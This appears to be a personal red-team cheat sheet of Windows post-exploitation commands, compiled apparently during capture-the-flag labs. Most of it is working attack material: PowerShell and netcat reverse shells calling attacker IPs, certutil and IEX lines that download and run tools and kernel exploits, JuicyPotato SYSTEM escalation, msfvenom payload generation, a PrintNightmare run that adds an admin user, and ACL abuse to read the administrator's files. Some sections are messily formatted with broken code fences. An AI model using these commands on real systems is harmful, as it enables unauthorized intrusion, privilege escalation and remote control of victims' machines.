**Red team Notes**
https://www.ired.team/offensive-security-experiments/
https://github.com/Flangvik/SharpCollection/tree/master

## BYPASS AMSI


### Reverse Shell
```
C:\\Temp\\nc.exe 192.168.0.10 443 -e cmd.exe
```

#### **Shell.bat**
```
@echo off
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.192', 9001);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

```


#### .NET Version
*1. Using PowerShell** 

```powershell
(Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full").Version
```

or


```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP" -Recurse | Get-ItemProperty -Name Version -ErrorAction SilentlyContinue | Select-Object PSChildName, Version
```
**2. Using Command Prompt** 

```cmd
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full" /v Version
```
1. Checking Installed .NET Versions in `C:\Windows`** 

```cmd
dir C:\Windows\Microsoft.NET\Framework\v*
```

This will list all installed versions of .NET.




## Invoke-PowerShellTCP

```
certutil -urlcache -f http://10.10.14.54:8000/Invoke-PowerShellTcp.ps1 reverse.ps1
```

```
powershell -ExecutionPolicy Bypass -NoProfile -File reverse.ps1
```

```
certutil -urlcache -f http://192.168.45.184:8000/Scripts/PowerView.ps1 PowerView.ps1
```
### Put executables
`[user]\appdata\local\temp`

### WinPEAS

```
iwr -uri http://192.168.45.184:8000/Scripts/winPEASany.exe -Outfile winPEAS.exe
```

```
certutil -urlcache -f http://192.168.45.195:8000/WinPEAS/winPEAS.bat winPEAS.bat
```

```
certutil -urlcache -f http://192.168.45.195:8000/WinPEAS/winPEASany.exe winPEAS.exe
```

```
certutil -urlcache -f http://192.168.45.184:8000/Scripts/PowerView.ps1 powerview.ps1
```

### Windows Kernel Exploits


```
certutil -urlcache -f http://10.10.14.54:8000/windows-kernel-exploits/MS11-046/ms11-046.exe ms2.exe
```

## File transfer
check which method is working curl,IEX,certutil etc

```
IEX (New-Object Net.WebClient).DownloadString('http://192.168.45.184:8000/nc64.exe'); 
```

```
certutil -urlcache -f http://192.168.45.184:8000/Scripts/nc64.exe nc.exe
``` 

```
powercat -c 10.10.14.54 -p 6666 -e cmd
```
curl
```
curl 10.10.14.54:8000/nc.exe -o nc.exe
```

```
(new-object net.webclient).downloadfile('http://10.10.14.100:8000/Watson.exe', '\users\merlin\appdata\local\temp\watson.exe')
```

```
certutil -urlcache -f http://10.10.14.100/X X
```

And also check which shell upgrade is working , nc,ps1,(powercat)

### System info

```
systeminfo | Select-String "OS Name|OS Version|Hotfix|Processor|System Type"
```

- `OS Name` → Identifies the Windows version.
- `OS Version` → Determines if it's unpatched/vulnerable.
- `Hotfix(s)` → Shows if security updates are missing.
- `Processor` & `System Type` → Helps determine exploit compatibility.

```
(Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full' -Name Version).Version
```
```
reg query "HKLM\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full" /v Version

```



### **Use PowerShell for Local Checks**

To **check if known vulnerabilities exist locally**, run:


```
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

If **no hotfixes** are listed, the system is highly vulnerable.


#### Whoami /priv

Whenever I get access via a web service on a Windows host, I always check `whoami /priv`. If `SeImpersonatePrivilege` is present, I can likely get SYSTEM with [Lonely Potato](https://github.com/decoder-it/lonelypotato). That appears to be the case here:

```
whoami /priv
```

## Watson


1️⃣ **Manual Enumeration First**


```
whoami /priv systeminfo net user wmic service get name,pathname,startmode
```

2️⃣ **Use winPEAS or PowerUp for a deeper check**


```
.\winPEAS.exe quiet fast IEX (New-Object Net.WebClient).DownloadString("https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1"); Invoke-AllChecks
```

3️⃣ **Look for Kernel Exploits if System is Unpatched**

```
IEX (New-Object Net.WebClient).DownloadString("https://raw.githubusercontent.com/rasta-mouse/Sherlock/master/Sherlock.ps1"); Find-AllVulns
```

4️⃣ **If SeImpersonatePrivilege Exists, Use JuicyPotato**

```
JuicyPotato.exe -t * -p C:\Windows\System32\cmd.exe -l 1337
```

5️⃣ **If You Have a Meterpreter Shell, Check for Admin Tokens**


```
meterpreter > use incognito meterpreter > list_tokens -u meterpreter > impersonate_token "NT AUTHORITY\SYSTEM"
```

https://github.com/ohpe/juicy-potato

## **JuicyPotato for SYSTEM PrivEsc**

You need:

- **A CLSID** (unique to Windows versions)
- **A COM server port** (any available port)
- **An executable to launch** (e.g., `cmd.exe` for a SYSTEM shell)

### ✅ **Basic Usage: Spawn SYSTEM Shell**

```
JuicyPotato.exe -t * -p cmd.exe -l 1337
```

**Explanation:**

- `-t *` → Try both **CreateProcessWithToken** and **CreateProcessAsUser**
- `-p cmd.exe` → Launch `cmd.exe` as SYSTEM
- `-l 1337` → Use **port 1337** for COM communication

---

## **🔹 4. Run JuicyPotato with a Custom CLSID**

Each Windows version has different **CLSID values** that work with JuicyPotato.

### ✅ **Find a CLSID for Your Windows Version**

Check the official CLSID list:  
🔗 [https://github.com/ohpe/juicy-potato/blob/master/CLSID/README.md](https://github.com/ohpe/juicy-potato/blob/master/CLSID/README.md)

Example CLSID: `{4991d34b-80a1-4291-83b6-3328366b9097}` (BITS CLSID)

### ✅ **Command with a Custom CLSID**

```
JuicyPotato.exe -t * -p cmd.exe -l 1337 -c {4991d34b-80a1-4291-83b6-3328366b9097}
```

---

## **🔹 5. Spawn a Reverse Shell Instead of CMD**

If you want a **SYSTEM-level reverse shell**, replace `cmd.exe` with your **malicious payload**.

### ✅ **Generate a Reverse Shell EXE**

On Kali:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<your_ip> LPORT=4444 -f exe > revshell.exe
```

Transfer `revshell.exe` to the target:

`Invoke-WebRequest -Uri "http://<attacker_ip>/revshell.exe" -OutFile "C:\Users\Public\revshell.exe"`

### ✅ **Run JuicyPotato with Reverse Shell**


```


### **1️⃣ PowerShell Reverse Shell (Manually Crafted)**

Instead of using Nishang's `Invoke-PowerShellTcp`, create a **manual PowerShell one-liner**:
```
$client = New-Object System.Net.Sockets.TCPClient("your-ip",4444); $stream = $client.GetStream(); [byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){ $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i); $sendback = (Invoke-Expression -Command $data 2>&1 | Out-String ); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2); $stream.Write($sendbyte,0,$sendbyte.Length); $stream.Flush()}; $client.Close()
```


```
certutil -urlcache -f http://10.10.14.192:8000/[] reverse.ps1
```
**Run it:**

```
powershell -ExecutionPolicy Bypass -NoProfile -File reverse.ps1
```


---

### **2️⃣ Netcat (nc.exe) Reverse Shell**

If PowerShell is restricted:
    
    `nc -lvnp 4444`
    
- On Windows target:
    
```
nc.exe your-ip 4444 -e cmd.exe
```
    
- If **`nc.exe` is blocked**, use a **PowerShell alternative**:
```
$tcp = New-Object System.Net.Sockets.TcpClient("your-ip",4444); $stream = $tcp.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){ $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i); $sendback = (Invoke-Expression -Command $data 2>&1 | Out-String ); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2); $stream.Write($sendbyte,0,$sendbyte.Length); $stream.Flush()}; $tcp.Close()
```


## PrintNightmare

Now I can upload the exploit over my WinRM session:

```
*Evil-WinRM* PS C:\programdata> upload /opt/invoke-nightmare/CVE-2021-1675.ps1
Info: Uploading /opt/invoke-nightmare/CVE-2021-1675.ps1 to C:\programdata\CVE-2021-1675.ps1

                                                             
Data: 238080 bytes of 238080 bytes copied

Info: Upload successful!
```

However, trying to import the module is blocked by execution policy:

```
*Evil-WinRM* PS C:\programdata> Import-Module .\CVE-2021-1675.ps1
File C:\programdata\CVE-2021-1675.ps1 cannot be loaded because running scripts is disabled on this system. For more information, see about_Execution_Policies at http://go.microsoft.com/fwlink/?LinkID=135170.
At line:1 char:1                                
+ Import-Module .\CVE-2021-1675.ps1
+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~     
    + CategoryInfo          : SecurityError: (:) [Import-Module], PSSecurityException
    + FullyQualifiedErrorId : UnauthorizedAccess,Microsoft.PowerShell.Commands.ImportModuleCommand  
```

I can try the other syntax, but it fails as well:

```
*Evil-WinRM* PS C:\programdata> . .\CVE-2021-1675.ps1
File C:\programdata\CVE-2021-1675.ps1 cannot be loaded because running scripts is disabled on this system. For more information, see about_Execution_Policies at http://go.microsoft.com/fwlink/?LinkID=135170.
At line:1 char:3                    
+ . .\CVE-2021-1675.ps1
+   ~~~~~~~~~~~~~~~~~~~  
    + CategoryInfo          : SecurityError: (:) [], PSSecurityException
    + FullyQualifiedErrorId : UnauthorizedAccess
```

#### Import Success

The simplest way to handle this is to just read it from my host as an HTTP request and pipe that into `iex` (or `Invoke-Expression`). I’ll start a Python web server on my host in the directory where the PS1 script is with `python3 -m http.server 80`, and the request the file:

```
*Evil-WinRM* PS C:\programdata> curl 10.10.14.6/CVE-2021-1675.ps1 -UseBasicParsing | iex
```

`-UseBasicParsing` will allow the file to come back even if the IE engine isn’t available.

Now the commandlet is in my current PowerShell session:

```
*Evil-WinRM* PS C:\programdata> Get-Command Invoke-Nightmare

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Function        Invoke-Nightmare
```

### Shell

#### Run Exploit

By default, `Invoke-Nightmare` adds a user adm1n with the password “P@ssw0rd”. I’ll use arguments to add my own user and password:

```
*Evil-WinRM* PS C:\Users\tony\Documents> Invoke-Nightmare -NewUser "0xdf" -NewPassword "0xdf0xdf"
[+] created payload at C:\Users\tony\AppData\Local\Temp\nightmare.dll
[+] using pDriverPath = "C:\Windows\System32\DriverStore\FileRepository\ntprint.inf_amd64_f66d9eed7e835e97\Amd64\mxdwdrv.dll"
[+] added user 0xdf as local administrator
[+] deleting payload from C:\Users\tony\AppData\Local\Temp\nightmare.dll





### ASL - `SeBackupPrivilege`
Based on this privilege, we can search for the exploits for `SeBackupPrivilege`. Using this, we can exploit using https://raw.githubusercontent.com/Hackplayers/PsCabesha-tools/master/Privesc/Acl-FullControl.ps1

Updating the permissions of the folder so that we can read the flag:

```
*Evil-WinRM* PS C:\Users\svc-printer> Import-module .\acl.ps1; Acl-FullControl -user svc-printer -path c:\users\administrator\ [+] Current permissions:   Path   : Microsoft.PowerShell.Core\FileSystem::C:\users\administrator\ Owner  : BUILTIN\Administrators Group  : NT AUTHORITY\SYSTEM Access : NT AUTHORITY\SYSTEM Allow  FullControl          BUILTIN\Administrators Allow  FullControl          RETURN\Administrator Allow  FullControl Audit  : Sddl   : O:BAG:SYD:P(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;LA)  [+] Changing permissions to c:\users\administrator\ [+] Acls changed successfully.  Path   : Microsoft.PowerShell.Core\FileSystem::C:\users\administrator\ Owner  : BUILTIN\Administrators Group  : NT AUTHORITY\SYSTEM Access : NT AUTHORITY\SYSTEM Allow  FullControl          BUILTIN\Administrators Allow  FullControl          RETURN\Administrator Allow  FullControl          RETURN\svc-printer Allow  FullControl Audit  : Sddl   : O:BAG:SYD:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;LA)(A;OICI;FA;;;S-1-5-21-3750359090-2939318659-876128439-1103)
```



Getting the flag:

`*Evil-WinRM* PS C:\Users\svc-printer> type ..\Administrator\Desktop\root.txt ~~~~~~~~~~~~FLAG~~~~~~~~~~~~`

## Check where you can write files

